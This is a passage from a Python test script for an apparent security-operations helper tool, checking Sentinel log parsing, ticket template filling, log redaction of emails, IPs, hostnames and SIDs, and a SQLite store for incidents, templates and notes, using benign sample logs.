    "OfficeWorkload": "Exchange",
    "ResultStatus": "True",
    "OfficeObjectId": "NAMPR01A011.PROD.OUTLOOK.COM/.../survey",
    "ClientIP": "203.0.113.20",
    "AccountName": "jdoe",
    "AccountUPNSuffix": "contoso.com",
    "Parameters": (
        '[{"Name":"AlwaysDeleteOutlookRulesBlob","Value":"False"},'
        '{"Name":"Force","Value":"False"},'
        '{"Name":"MoveToFolder","Value":"Operations"},'
        '{"Name":"Name","Value":"Auto-archive"},'
        '{"Name":"StopProcessingRules","Value":"True"}]'
    ),
}
roa = mapper.parse(json.dumps(SENTINEL_OFFICE_ACTIVITY_LOG))
check("sentinel office activity detect", roa["label"] == "OfficeActivity")
check("sentinel office activity matched exactly", roa["matched"] is True)
check("sentinel office activity user (UserKey preferred)", roa["canonical"]["user"] == "jdoe@contoso.com")
check("sentinel office activity src_ip", roa["canonical"]["src_ip"] == "203.0.113.20")
check("sentinel office activity event_id", roa["canonical"]["event_id"] == "New-InboxRule")
check("sentinel office activity result", roa["canonical"]["result"] == "True")
check(
    "sentinel office activity all_parameters flattens the JSON-string Parameters field",
    roa["canonical"]["all_parameters"]
    == "AlwaysDeleteOutlookRulesBlob=False; Force=False; MoveToFolder=Operations; Name=Auto-archive; StopProcessingRules=True",
)

# --- Sentinel Device Network Events (DeviceNetworkEvents) ---
SENTINEL_DEVICE_NETWORK_LOG = {
    "ActionType": "SslConnectionInspected",
    "AdditionalFields": {
        "server_name": "outlook.office365.com",
        "version": "TLSv12",
        "subject": "CN=outlook.office365.com,O=Microsoft Corporation",
        "issuer": "CN=Microsoft TLS G2 ECC CA OCSP 06,O=Microsoft Corporation,C=US",
        "cipher": "TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384",
        "ja3": "091f51a7a1c3a4504a224cc081ce9cee",
        "ja3s": "42ec7b1db61428bf1cc6e01b9ef02b04",
        "ja4": "t12d1809h2_4b22cbed5bed_7af1ed941c26",
        "ja4s": "t1206h2_c02c_9bd66850b8f2",
    },
    "DeviceName": "WORKSTATION-07",
    "InitiatingProcessAccountDomain": "CONTOSO",
    "InitiatingProcessAccountName": "jdoe",
    "InitiatingProcessAccountUpn": "jdoe@contoso.com",
    "InitiatingProcessCommandLine": "C:\\Program Files\\Outlook\\outlook.exe",
    "InitiatingProcessFileName": "outlook.exe",
    "InitiatingProcessParentFileName": "explorer.exe",
    "InitiatingProcessSHA256": "f58b4b4f816d81eb1d1f6b4931e7620f24bb0ad96d576535769fdb56ede8aec2",
    "LocalIP": "10.0.0.15",
    "LocalPort": 51234,
    "Protocol": "Tcp",
    "RemoteIP": "40.97.0.10",
    "RemotePort": 443,
    "TimeGenerated": "2026-07-03T16:39:40.2234363Z",
}
rdn = mapper.parse(json.dumps(SENTINEL_DEVICE_NETWORK_LOG))
check("sentinel device network detect", rdn["label"] == "Device Network Events")
check("sentinel device network matched exactly", rdn["matched"] is True)
check("sentinel device network host", rdn["canonical"]["host"] == "WORKSTATION-07")
check("sentinel device network src_ip", rdn["canonical"]["src_ip"] == "10.0.0.15")
check("sentinel device network dst_ip", rdn["canonical"]["dst_ip"] == "40.97.0.10")
check("sentinel device network process", rdn["canonical"]["process"] == "outlook.exe")
check("sentinel device network remote_port", rdn["canonical"]["remote_port"] == "443")
check("sentinel device network server_name (nested AdditionalFields)", rdn["canonical"]["server_name"] == "outlook.office365.com")
check("sentinel device network ja4", rdn["canonical"]["ja4"] == "t12d1809h2_4b22cbed5bed_7af1ed941c26")

# --- Sentinel Device Process Events (DeviceProcessEvents) ---
SENTINEL_DEVICE_PROCESS_LOG = {
    "AccountDomain": "nt authority",
    "AccountName": "system",
    "AccountSid": "S-1-5-18",
    "ActionType": "ProcessCreated",
    "DeviceName": "WORKSTATION-07",
    "FileName": "svchost.exe",
    "FolderPath": "C:\\Windows\\System32\\svchost.exe",
    "InitiatingProcessAccountDomain": "nt authority",
    "InitiatingProcessAccountName": "system",
    "InitiatingProcessCommandLine": "services.exe",
    "InitiatingProcessFileName": "services.exe",
    "InitiatingProcessId": 1168,
    "InitiatingProcessSHA256": "f58b4b4f816d81eb1d1f6b4931e7620f24bb0ad96d576535769fdb56ede8aec2",
    "InitiatingProcessSignatureStatus": "Valid",
    "InitiatingProcessSignerType": "OsVendor",
    "LogonId": 999,
    "MD5": "8ec922c7a58a8701ab481b7be9644536",
    "ProcessCommandLine": "svchost.exe -k wusvcs -p -s WaaSMedicSvc",
    "ProcessCreationTime": "2026-07-03T16:42:22.7967544Z",
    "ProcessId": 5664,
    "ProcessIntegrityLevel": "System",
    "SHA1": "3f64c98f22da277a07cab248c44c56eedb796a81",
    "SHA256": "949bfb5b4c7d58d92f3f9c5f8ec7ca4ceaffd10ec5f0020f0a987c472d61c54b",
}
rdp = mapper.parse(json.dumps(SENTINEL_DEVICE_PROCESS_LOG))
check("sentinel device process detect", rdp["label"] == "Device Process Events")
check("sentinel device process matched exactly", rdp["matched"] is True)
check("sentinel device process user", rdp["canonical"]["user"] == "system")
check("sentinel device process host", rdp["canonical"]["host"] == "WORKSTATION-07")
check("sentinel device process cmdline", rdp["canonical"]["cmdline"] == "svchost.exe -k wusvcs -p -s WaaSMedicSvc")
check("sentinel device process parent_process", rdp["canonical"]["parent_process"] == "services.exe")
check("sentinel device process account_sid", rdp["canonical"]["account_sid"] == "S-1-5-18")
check("sentinel device process logon_id", rdp["canonical"]["logon_id"] == "999")
check("sentinel device process process_sha256", rdp["canonical"]["process_sha256"].startswith("949bfb5b"))
check("sentinel device process parent_signature_status", rdp["canonical"]["parent_signature_status"] == "Valid")

# --- fill_template: {field} and #tag syntax ---
data = {"user": "jdoe", "host": "srv1", "src_ip": "1.2.3.4"}
check(
    "fill_template {field} substitutes, missing shows marker",
    fill_template("User {user} on {host}. Missing: {process}", data)
    == "User jdoe on srv1. Missing: [process]",
)
check(
    "fill_template #tag substitutes known field",
    fill_template("seen from #src_ip on #host", data) == "seen from 1.2.3.4 on srv1",
)
check(
    "fill_template #tag leaves unknown tag untouched (no corruption)",
    fill_template("see ticket #1234 for #unknown_field details", data)
    == "see ticket #1234 for #unknown_field details",
)
check(
    "fill_template mixes {field} and #tag in one string",
    fill_template("{user} logged in from #src_ip", data) == "jdoe logged in from 1.2.3.4",
)

# --- find_unresolved_tag_spans: powers the "highlight unresolved tags"
# feature in the ticket output box (bold+yellow) - in isolation from any
# Tkinter widget, since the span-finding logic itself is pure ---
KNOWN_TAG_FIELDS = {"user", "host", "src_ip", "analysis"}
UNRESOLVED_SAMPLE_TEXT = (
    "User {user} from #src_ip, ticket #1234, host [host], "
    "note [redacted], missing {process}"
)
unresolved_spans = find_unresolved_tag_spans(UNRESOLVED_SAMPLE_TEXT, KNOWN_TAG_FIELDS)
unresolved_matches = [UNRESOLVED_SAMPLE_TEXT[s:e] for s, e in unresolved_spans]
check("find_unresolved_tag_spans flags a {field} placeholder", "{user}" in unresolved_matches)
check(
    "find_unresolved_tag_spans flags {field} even when the field name isn't in known_fields",
    "{process}" in unresolved_matches,
)
check("find_unresolved_tag_spans flags a recognized #tag", "#src_ip" in unresolved_matches)
check("find_unresolved_tag_spans flags a recognized [field] marker", "[host]" in unresolved_matches)
check("find_unresolved_tag_spans leaves an unrelated #ticket-number hashtag alone", "#1234" not in unresolved_matches)
check("find_unresolved_tag_spans leaves unrelated bracketed text alone", "[redacted]" not in unresolved_matches)
check("find_unresolved_tag_spans returns exactly the 4 expected hits", len(unresolved_matches) == 4)
check(
    "find_unresolved_tag_spans span offsets round-trip back to the exact substring",
    all(UNRESOLVED_SAMPLE_TEXT[s:e] == m for (s, e), m in zip(unresolved_spans, unresolved_matches)),
)
check("find_unresolved_tag_spans on fully-resolved text returns nothing", find_unresolved_tag_spans("User jdoe from 1.2.3.4, ticket #1234", KNOWN_TAG_FIELDS) == [])
check("find_unresolved_tag_spans on empty text returns nothing", find_unresolved_tag_spans("", KNOWN_TAG_FIELDS) == [])
check("find_unresolved_tag_spans field-name matching is case-insensitive", find_unresolved_tag_spans("seen on #HOST", {"host"}) == [(8, 13)])

# --- remove_unresolved_tags: powers the "Remove Unresolved Tags" button in
# the Incident Workspace, built directly on find_unresolved_tag_spans ---
removed_sample = remove_unresolved_tags(UNRESOLVED_SAMPLE_TEXT, KNOWN_TAG_FIELDS)
check("remove_unresolved_tags strips a {field} placeholder", "{user}" not in removed_sample)
check("remove_unresolved_tags strips a {field} placeholder not in known_fields", "{process}" not in removed_sample)
check("remove_unresolved_tags strips a recognized #tag", "#src_ip" not in removed_sample)
check("remove_unresolved_tags strips a recognized [field] marker", "[host]" not in removed_sample)
check("remove_unresolved_tags leaves an unrelated #ticket-number hashtag alone", "#1234" in removed_sample)
check("remove_unresolved_tags leaves unrelated bracketed text alone", "[redacted]" in removed_sample)
check("remove_unresolved_tags on fully-resolved text returns it unchanged", remove_unresolved_tags("User jdoe from 1.2.3.4, ticket #1234", KNOWN_TAG_FIELDS) == "User jdoe from 1.2.3.4, ticket #1234")
check("remove_unresolved_tags on empty text returns empty text", remove_unresolved_tags("", KNOWN_TAG_FIELDS) == "")
check("remove_unresolved_tags collapses the space left behind mid-sentence", remove_unresolved_tags("login from #host now", {"host"}) == "login from now")
check("remove_unresolved_tags on a lone tag leaves no stray spaces", remove_unresolved_tags("#analysis", {"analysis"}) == "")
check(
    "remove_unresolved_tags removes a tag alone on its own line but keeps the blank line, not collapsing paragraph structure",
    remove_unresolved_tags("Line one\n#analysis\nLine two", {"analysis"}) == "Line one\n\nLine two",
)
check(
    "remove_unresolved_tags removes multiple tags in one pass without corrupting offsets",
    remove_unresolved_tags("{user} logged into {host} via #src_ip", {"user", "host", "src_ip"}) == "logged into via",
)

# --- sanitize_text: powers the Sanitize Logs tab. Every category redacts
# to the exact same plain "REDACTED" literal (not a numbered placeholder
# like EMAIL_1/IP_2/HOST_1) - the analyst asked for this explicitly so
# nothing about a real value (or even which category caught it) survives
# into the output text. `counts` still separately tracks how many
# DISTINCT values each category caught, purely for the on-screen summary;
# that bookkeeping is internal and never shows up in the sanitized text
# itself. ---
SANITIZE_SAMPLE = (
    '{"HostName": "WORKSTATION-07", "ClientIP": "10.1.2.3"}\n'
    "User john.doe@contoso.com logged in from 10.1.2.3 to srv-dc01.contoso.com\n"
    "Second event from john.doe@contoso.com and 10.1.2.3, also 10.1.2.4\n"
    "Ticket INC-1234 opened. MAC 00:1A:2B:3C:4D:5E. "
    "SID S-1-5-21-1111111111-2222222222-3333333333-1001\n"
    "Timestamp 12:30:45 should not become an IPv6 address.\n"
    "IPv6 seen: fe80::1a2b:3c4d:5e6f:7a8b\n"
)
san_out, san_counts, san_spans = sanitize_text(SANITIZE_SAMPLE)
check("sanitize_text redacts email addresses to the literal REDACTED (not EMAIL_1)", "john.doe@contoso.com" not in san_out)
check("sanitize_text counts a repeated email as one distinct value even though both mentions render identically", san_counts["email"] == 1)
check("sanitize_text redacts IPv4 addresses to the literal REDACTED (not IP_1)", "10.1.2.3" not in san_out and "10.1.2.4" not in san_out)
check("sanitize_text counts two distinct IPv4 values even though both render identically", san_counts["ipv4"] == 2)
check("sanitize_text redacts MAC addresses to the literal REDACTED (not MAC_1)", "00:1A:2B:3C:4D:5E" not in san_out)
check("sanitize_text redacts Windows SIDs to the literal REDACTED (not SID_1)", "S-1-5-21" not in san_out)
check("sanitize_text redacts IPv6 addresses to the literal REDACTED (not IPV6_1)", "fe80::" not in san_out)
check("sanitize_text leaves an HH:MM:SS timestamp alone (not mistaken for IPv6)", "12:30:45" in san_out)
check("sanitize_text leaves a ticket/incident number alone", "INC-1234" in san_out)
check(
    "sanitize_text preserves a JSON key name even when it collides with a hostname prefix",
    '"HostName"' in san_out and '"ClientIP"' in san_out,
)
check("sanitize_text redacts the JSON value next to a protected key", "WORKSTATION-07" not in san_out)
check(
    "sanitize_text counts reflect distinct values per category, not total occurrences, even though every category renders as REDACTED",
    # "HostName" (the JSON key) case-insensitively matches the "hostname"
    # entry in the JSON-key-based detection list, so "WORKSTATION-07" is
    # caught by json_fields BEFORE the regex-based hostname stage runs -
    # leaving only "srv-dc01" for that regex stage to catch on its own,
    # hence hostname: 1 here, not 2. hostname/domain each independently
    # count "srv-dc01" and "contoso.com" even though the domain stage's
    # own pattern ends up sweeping the already-redacted "REDACTED" text
    # together with ".contoso.com" into one merged replacement (see
    # sanitize_text's docstring) - the per-category counts recorded
    # BEFORE that merge happens are unaffected.
    san_counts == {"json_fields": 1, "email": 1, "mac": 1, "sid": 1, "ipv6": 1, "ipv4": 2, "hostname": 1, "domain": 1},
)
check(
    "sanitize_text spans exactly cover every REDACTED literal actually inserted",
    [san_out[s:e] for s, e in san_spans] == ["REDACTED"] * san_out.count("REDACTED"),
)
check(
    "sanitize_text spans don't overlap and are sorted",
    all(san_spans[i][1] <= san_spans[i + 1][0] for i in range(len(san_spans) - 1)),
)
check(
    "sanitize_text leaves untouched text (like the ticket number) outside any span",
    not any(s <= san_out.index("INC-1234") < e for s, e in san_spans),
)

# --- sanitize_text false-positive regressions: hostname/domain detection
# must not sweep up ordinary Windows/code terminology that merely LOOKS
# like a hostname prefix or a dotted domain name ---
san_ps_out, san_ps_counts, _ = sanitize_text(
    r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
)
check(
    "sanitize_text does not mistake 'Windows'/'WindowsPowerShell' for a WIN-prefixed hostname",
    "REDACTED" not in san_ps_out and san_ps_out == r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
)
check(
    "sanitize_text does not mistake 'powershell.exe' for a domain name (.exe isn't a TLD)",
    san_ps_counts["domain"] == 0,
)

san_wh_out, san_wh_counts, _ = sanitize_text(
    'Write-Host ("RankCalc A1 (unchanged?): {0}" -f $rc.Cells.Item(1,1).Value2)'
)
check(
    "sanitize_text does not mistake the Write-Host cmdlet for a bare 'Host' hostname",
    "REDACTED" not in san_wh_out and san_wh_counts["hostname"] == 0,
)
check(
    "sanitize_text does not mistake a dotted property chain ($rc.Cells.Item) for a domain",
    san_wh_counts["domain"] == 0 and "$rc.Cells.Item" in san_wh_out,
)

san_real_out, san_real_counts, _ = sanitize_text(
    "host WORKSTATION-07 talked to contoso.com from srv-dc01.fabrikam.net"
)
check(
    "sanitize_text still counts 2 distinct real hyphen/digit-suffixed hostnames after the false-positive fix",
    san_real_counts["hostname"] == 2 and "WORKSTATION-07" not in san_real_out and "srv-dc01" not in san_real_out,
)
check(
    "sanitize_text still counts 2 distinct real domains with recognized TLDs after the false-positive fix",
    san_real_counts["domain"] == 2 and "contoso.com" not in san_real_out and "fabrikam.net" not in san_real_out,
)
check(
    "sanitize_text output for the real hostname+domain sample contains only REDACTED where values were",
    san_real_out == "host REDACTED talked to REDACTED from REDACTED",
)

san_disabled, san_disabled_counts, _ = sanitize_text("Contact bob@example.com", categories={"email": False, "domain": False})
check("sanitize_text leaves a category alone when disabled", "bob@example.com" in san_disabled)
check("sanitize_text reports 0 for a disabled category", san_disabled_counts["email"] == 0)

san_kw, _, san_kw_spans = sanitize_text("Project CODENAME-FALCON is affected", keyword_pairs=[("CODENAME-FALCON", "PROJECT_X")])
check("sanitize_text applies custom keyword replacements (an analyst-chosen string, not REDACTED)", san_kw == "Project PROJECT_X is affected")
check(
    "sanitize_text keyword-replacement span lands at the exact replaced offset",
    san_kw_spans == [(8, 17)] and san_kw[8:17] == "PROJECT_X",
)

san_kw_ci, _, _ = sanitize_text("codename-falcon and CODENAME-FALCON", keyword_pairs=[("CODENAME-FALCON", "PROJECT_X")])
check("sanitize_text custom keyword replacement is case-insensitive", san_kw_ci == "PROJECT_X and PROJECT_X")

check(
    "sanitize_text on empty text returns empty with zero counts and no spans",
    sanitize_text("") == ("", {c: 0 for c in SANITIZE_CATEGORIES}, []),
)
check("SANITIZE_CATEGORIES and SANITIZE_CATEGORY_LABELS cover the same set", set(SANITIZE_CATEGORIES) == set(SANITIZE_CATEGORY_LABELS.keys()))

# --- sanitize_text: JSON-key-based detection. Regex alone can't
# recognize a bare username ("jdoe") or an unconventionally-named host
# ("SFO-FIN-01"), so sanitize_text also parses the pasted text as JSON
# and pulls values out of a fixed list of known dotted field paths. These
# fields mix usernames, device/asset names, and Windows domain names, so
# rather than mischaracterize them under separate "account"/"hostname"
# categories, every one of them is redacted with a plain "REDACTED"
# literal (no numbering) under one "json_fields" category. Same value
# seen via different keys (or in free text elsewhere in the log) must
# still be swept and redacted too. ---
JSON_KEY_SAMPLE_LOG = {
    "hostname": "SFO-FIN-01",
    "destination_asset": "SFO-FIN-01",
    "source_asset": "jdoe-laptop",
    "account": "jdoe",
    "process": {
        "username": "jdoe",
        "account_domain": "CONTOSO",
        "exe_file": {"owner": "CONTOSO\\jdoe"},
    },
    "parent_process": {
        "username": "SYSTEM",
        "account_domain": "NT AUTHORITY",
        "exe_file": {"owner": "NT AUTHORITY\\SYSTEM"},
    },
}
JSON_KEY_SAMPLE_TEXT = (
    json.dumps(JSON_KEY_SAMPLE_LOG)
    + "\nUser jdoe logged into SFO-FIN-01 from jdoe-laptop, escalated by CONTOSO\\jdoe"
)
jk_out, jk_counts, jk_spans = sanitize_text(JSON_KEY_SAMPLE_TEXT)
check(
    "sanitize_text JSON-key detection redacts an unconventional hostname (no WORKSTATION/SERVER/etc prefix) via the 'hostname' JSON key",
    "SFO-FIN-01" not in jk_out and '"hostname": "REDACTED"' in jk_out,
)
check(
    "sanitize_text JSON-key detection redacts destination_asset carrying the same value as hostname",
    '"destination_asset": "REDACTED"' in jk_out,
)
check(
    "sanitize_text JSON-key detection fully redacts a different asset value (source_asset) as one clean whole, not a partial fragment",
    "jdoe-laptop" not in jk_out and '"source_asset": "REDACTED"' in jk_out and "REDACTED-laptop" not in jk_out,
)
check(
    "sanitize_text JSON-key detection redacts a bare username via 'account' and 'process.username'",
    '"account": "REDACTED"' in jk_out and '"process": {"username": "REDACTED"' in jk_out,
)
check(
    "sanitize_text JSON-key detection redacts process.account_domain (a Windows domain, not a username/host) as REDACTED too",
    '"account_domain": "REDACTED"' in jk_out,
)
check(
    "sanitize_text JSON-key detection redacts parent_process fields (username/account_domain both different real values than the child process)",
    '"parent_process": {"username": "REDACTED", "account_domain": "REDACTED"' in jk_out and "SYSTEM" not in jk_out,
)
check(
    "sanitize_text JSON-key propagation: the same values mentioned again in free text outside any JSON key are redacted too",
    "User REDACTED logged into REDACTED from REDACTED, escalated by REDACTED" in jk_out,
)
check(
    "sanitize_text JSON-key detection counts several distinct values even though they all render as the same REDACTED text",
    jk_counts["json_fields"] >= 6,
)

# --- json_fields detection is case-insensitive and skipped when the
# category is disabled ---
jk_ci_out, jk_ci_counts, _ = sanitize_text('{"user": "JDoe"}\nUser jdoe signed in.')
check(
    "sanitize_text JSON-key detection is case-insensitive across JSON and free text",
    "JDoe" not in jk_ci_out and "jdoe" not in jk_ci_out and jk_ci_out.count("REDACTED") == 2,
)
jk_disabled_out, jk_disabled_counts, _ = sanitize_text(
    '{"hostname": "SFO-FIN-01", "account": "jdoe"}', categories={"json_fields": False}
)
check(
    "sanitize_text JSON-key detection is skipped entirely when json_fields is disabled",
    "SFO-FIN-01" in jk_disabled_out and "jdoe" in jk_disabled_out and jk_disabled_counts["json_fields"] == 0,
)

# --- source_account/destination_account are also recognized JSON keys
# (added after the analyst flagged these were missing from the original
# key list) ---
SRC_DST_ACCOUNT_TEXT = (
    '{"source_account": "jdoe", "destination_account": "asmith"}'
    "\nUser jdoe accessed a resource as asmith"
)
sda_out, sda_counts, _ = sanitize_text(SRC_DST_ACCOUNT_TEXT)
check(
    "sanitize_text redacts source_account via the JSON key list",
    "jdoe" not in sda_out and '"source_account": "REDACTED"' in sda_out,
)
check(
    "sanitize_text redacts destination_account via the JSON key list",
    "asmith" not in sda_out and '"destination_account": "REDACTED"' in sda_out,
)
check(
    "sanitize_text source_account/destination_account values propagate to free text outside the JSON",
    "User REDACTED accessed a resource as REDACTED" in sda_out,
)
check("sanitize_text source_account/destination_account count 2 distinct values", sda_counts["json_fields"] == 2)

# --- DB layer ---
with tempfile.TemporaryDirectory() as d:
    db_path = os.path.join(d, "test.db")
    db = DB(db_path)
    templates = db.list_templates()
    check("seed templates loaded", len(templates) == 6)
    names = {t["name"] for t in templates}
    check("seed includes O365 auth escalation", "Suspicious O365 Authentication" in names)
    check("seed includes inbox rule escalation", "Suspicious O365 Inbox Rule" in names)
    check("seed includes process escalation", "Malicious Process Execution" in names)
    check(
        "seed names don't have a redundant category suffix",
        not any(n.endswith("- Escalation") or "- False Positive" in n for n in names),
    )
    categories = {t["category"] for t in templates}
    check("seed uses escalation/false_positive categories", categories == {"escalation", "false_positive"})

    tid = db.add_template("false_positive", "Test FP", "Test", "Body {user}")
    t = db.get_template(tid)
    check("template add/get", t["name"] == "Test FP" and t["category"] == "false_positive")

    db.update_template(tid, "false_positive", "Test FP 2", "Test", "Body2 {user}")
    t2 = db.get_template(tid)
    check("template update", t2["name"] == "Test FP 2")

    db.delete_template(tid)
    check("template delete", db.get_template(tid) is None)

    iid = db.add_incident("Test Incident", "{}", "analysis text", "output text", "{}")
    inc = db.get_incident(iid)
    check("incident add/get", inc["title"] == "Test Incident")

    db.update_incident(iid, "Renamed Incident", "{}", "a2", "o2", "{}")
    inc2 = db.get_incident(iid)
    check("incident update", inc2["title"] == "Renamed Incident")

    results = db.list_incidents("Renamed")
    check("incident search", len(results) == 1)

    db.rename_incident(iid, "INC-1234 - Phishing Case")
    inc3 = db.get_incident(iid)
    check("rename_incident changes title", inc3["title"] == "INC-1234 - Phishing Case")
    check("rename_incident leaves other fields untouched", inc3["analysis"] == "a2" and inc3["output"] == "o2")

    check("new incidents default to Open status", inc3["status"] == "Open")

    db.update_incident_status(iid, "Escalated")
    inc4 = db.get_incident(iid)
    check("update_incident_status changes status", inc4["status"] == "Escalated")
    check("update_incident_status leaves title untouched", inc4["title"] == "INC-1234 - Phishing Case")

    iid2 = db.add_incident("Second Incident", "{}", "a", "o", "{}")
    escalated_only = db.list_incidents(status="Escalated")
    check("list_incidents status filter returns just the matching incident", len(escalated_only) == 1 and escalated_only[0]["id"] == iid)
    closed_only = db.list_incidents(status="Closed")
    check("list_incidents status filter excludes non-matching incidents", closed_only == [])
    all_statuses = db.list_incidents(status="all")
    check("list_incidents status='all' returns everything", len(all_statuses) == 2)
    db.delete_incident(iid2)

    check("INCIDENT_STATUSES includes the expected values", set(INCIDENT_STATUSES) == {"Open", "Escalated", "Closed", "False Positive"})

    db.delete_incident(iid)
    check("incident delete", db.get_incident(iid) is None)

    nid = db.add_note("KB00001 - VPN Split Tunnel", "Reference: this is expected for remote sales staff.")
    note = db.get_note(nid)
    check("note add/get", note["title"] == "KB00001 - VPN Split Tunnel")

    db.update_note(nid, "KB00001 - VPN Split Tunnel (updated)", "New body text")
    note2 = db.get_note(nid)
    check("note update", note2["title"] == "KB00001 - VPN Split Tunnel (updated)" and note2["body"] == "New body text")

    note_results = db.list_notes("VPN")
    check("note search", len(note_results) == 1)
    check("note search no match returns empty", db.list_notes("nonexistent_xyz") == [])

    db.delete_note(nid)
    check("note delete", db.get_note(nid) is None)

    kid = db.add_sanitize_keyword("Project Falcon", "PROJECT_X")
    kw = db.get_sanitize_keyword(kid)
    check("sanitize_keyword add/get", kw["keyword"] == "Project Falcon" and kw["replacement"] == "PROJECT_X")

    db.update_sanitize_keyword(kid, "Project Falcon", "PROJECT_Y")
    kw2 = db.get_sanitize_keyword(kid)
    check("sanitize_keyword update", kw2["replacement"] == "PROJECT_Y")

    kid2 = db.add_sanitize_keyword("acme corp", "CLIENT_A")
    kw_list = db.list_sanitize_keywords()
    check("list_sanitize_keywords returns every saved keyword", len(kw_list) == 2)
    check(
        "list_sanitize_keywords is ordered alphabetically case-insensitively",
        [k["keyword"] for k in kw_list] == ["acme corp", "Project Falcon"],
    )

    db.delete_sanitize_keyword(kid2)
    check("sanitize_keyword delete", db.get_sanitize_keyword(kid2) is None)
    check("list_sanitize_keywords reflects the delete", len(db.list_sanitize_keywords()) == 1)

    db.delete_sanitize_keyword(kid)

# --- migration: an existing DB with the old 'canned' category and old
# suffixed template names gets cleaned up automatically on open ---
with tempfile.TemporaryDirectory() as d:
    db_path = os.path.join(d, "legacy.db")
    db2 = DB(db_path)
    # simulate a leftover row from an older version of the app
    db2.conn.execute(
        "INSERT INTO templates (category, name, alert_type, body, created_at, updated_at) "
        "VALUES ('canned', 'My Custom Canned Response - Escalation', 'Test', 'Body', '', '')"
    )
    db2.conn.commit()
    db2._migrate_template_category_and_names()
    rows = {t["name"]: t["category"] for t in db2.list_templates()}
    check("legacy 'canned' category migrated to 'false_positive'", rows["My Custom Canned Response - Escalation"] == "false_positive")
    check("legacy seed name suffix migrated on re-open", "Suspicious O365 Authentication" in rows and rows["Suspicious O365 Authentication"] == "escalation")

# --- migration: an incidents table from before the status column existed
# gets the column added automatically (defaulting existing rows to
# 'Open') the next time the DB is opened, with no data loss. ---
with tempfile.TemporaryDirectory() as d:
    db_path = os.path.join(d, "legacy_status.db")
    raw_conn = sqlite3.connect(db_path)
    raw_conn.execute(
        "CREATE TABLE incidents (id INTEGER PRIMARY KEY AUTOINCREMENT, "
        "title TEXT, raw_logs TEXT, analysis TEXT, output TEXT, "
        "extracted_json TEXT, created_at TEXT, updated_at TEXT)"
    )
    raw_conn.execute(
        "INSERT INTO incidents (title, raw_logs, analysis, output, "
        "extracted_json, created_at, updated_at) VALUES "
        "('Pre-migration Incident', '{}', 'a', 'o', '{}', '', '')"
    )
    raw_conn.commit()
    raw_conn.close()

    db_legacy_status = DB(db_path)
    legacy_inc = db_legacy_status.list_incidents()[0]
    check("legacy incidents table gains a status column on open", "status" in legacy_inc)
    check("legacy incident rows default to Open status", legacy_inc["status"] == "Open")
    db_legacy_status.update_incident_status(legacy_inc["id"], "Closed")
    check("status column is fully usable after migration", db_legacy_status.get_incident(legacy_inc["id"])["status"] == "Closed")

# --- template export/import: sharing templates between analysts ---
with tempfile.TemporaryDirectory() as d:
    db_path = os.path.join(d, "export_test.db")
    db3 = DB(db_path)

    all_export = db3.export_templates()
    check("export_templates returns every template by default", len(all_export) == 6)
    check("export_templates omits id/timestamps", "id" not in all_export[0] and "created_at" not in all_export[0])

    some_ids = [t["id"] for t in db3.list_templates()[:2]]
    subset_export = db3.export_templates(some_ids)
    check("export_templates(ids) returns only the requested templates", len(subset_export) == 2)

    # importing into a fresh DB: brand-new names come straight in
    db_path2 = os.path.join(d, "import_test.db")
    db4 = DB(db_path2)
    db4.conn.execute("DELETE FROM templates")
    db4.conn.commit()
    imported, skipped = db4.import_templates(all_export)
    check("import_templates imports all new templates", imported == 6 and skipped == [])
    check("import_templates round-trip preserves names", {t["name"] for t in db4.list_templates()} == {t["name"] for t in all_export})

    # importing again without overwrite: everything is a duplicate by name
    imported2, skipped2 = db4.import_templates(all_export)
    check("import_templates skips existing names by default", imported2 == 0 and len(skipped2) == 6)

    # importing with overwrite=True updates the existing rows in place
    modified = [dict(all_export[0])]
    modified[0]["body"] = "CHANGED BODY"
    imported3, skipped3 = db4.import_templates(modified, overwrite=True)
    check("import_templates overwrite updates existing template", imported3 == 1 and skipped3 == [])
    updated_row = next(t for t in db4.list_templates() if t["name"] == modified[0]["name"])
    check("import_templates overwrite actually changed the body", updated_row["body"] == "CHANGED BODY")

# --- field mapping profile export/import: sharing custom log types ---
with tempfile.TemporaryDirectory() as d:
    mapping_path = os.path.join(d, "mappings.json")
    with open(mapping_path, "w", encoding="utf-8") as f:
        json.dump(mapper.config, f)
    mapper2 = FieldMapper(mapping_path)

    original_count = len(mapper2.config["profiles"])
    one_id = mapper2.config["profiles"][0]["id"]
    exported_one = mapper2.export_profiles([one_id])
    check("export_profiles(ids) returns just the requested profile", len(exported_one) == 1 and exported_one[0]["id"] == one_id)

    exported_all = mapper2.export_profiles()
    check("export_profiles() returns every profile", len(exported_all) == original_count)

    # importing a profile whose id already exists is skipped by default
    imported_p, skipped_p = mapper2.import_profiles(exported_one)
    check("import_profiles skips an existing id by default", imported_p == 0 and skipped_p == [one_id])
    check("import_profiles skip leaves profile count unchanged", len(mapper2.config["profiles"]) == original_count)

    # importing with overwrite=True replaces it in place
    changed = json.loads(json.dumps(exported_one))
    changed[0]["label"] = "CHANGED LABEL"
    imported_p2, skipped_p2 = mapper2.import_profiles(changed, overwrite=True)
    check("import_profiles overwrite replaces the existing profile", imported_p2 == 1 and skipped_p2 == [])
    check("import_profiles overwrite actually changed the label", mapper2.config["profiles"][0]["label"] == "CHANGED LABEL")
    check("import_profiles overwrite doesn't change profile count", len(mapper2.config["profiles"]) == original_count)

    # importing a brand-new profile id appends it
    new_profile = {
        "id": "custom_phishing_alert",
        "label": "Custom Phishing Alert",
        "detect_keys": ["phish_indicator"],
        "fields": {"user": "user", "src_ip": "src_ip"},
    }
    imported_p3, skipped_p3 = mapper2.import_profiles([new_profile])
    check("import_profiles appends a brand-new profile id", imported_p3 == 1 and skipped_p3 == [])
    check("import_profiles new profile count grew by one", len(mapper2.config["profiles"]) == original_count + 1)
    check("import_profiles persisted the new profile to disk", any(p["id"] == "custom_phishing_alert" for p in json.load(open(mapping_path))["profiles"]))

# --- field reordering: a profile's "fields" dict order IS its display
# order - both in the Field Mappings tab's tree and, more importantly, in
# FieldMapper.parse()'s field_order for the Extracted Fields table - this
# is the mechanism the Field Mappings tab's Move Field Up/Down buttons
# rely on. Verify reordering a profile's fields dict survives a
# save_config() -> reload round trip, and that parse() picks up the new
# order afterward. ---
with tempfile.TemporaryDirectory() as d:
    reorder_mapping_path = os.path.join(d, "reorder_mappings.json")
    with open(reorder_mapping_path, "w", encoding="utf-8") as f:
        json.dump(
            {
                "profiles": [
                    {
                        "id": "reorder_test",
                        "label": "Reorder Test",
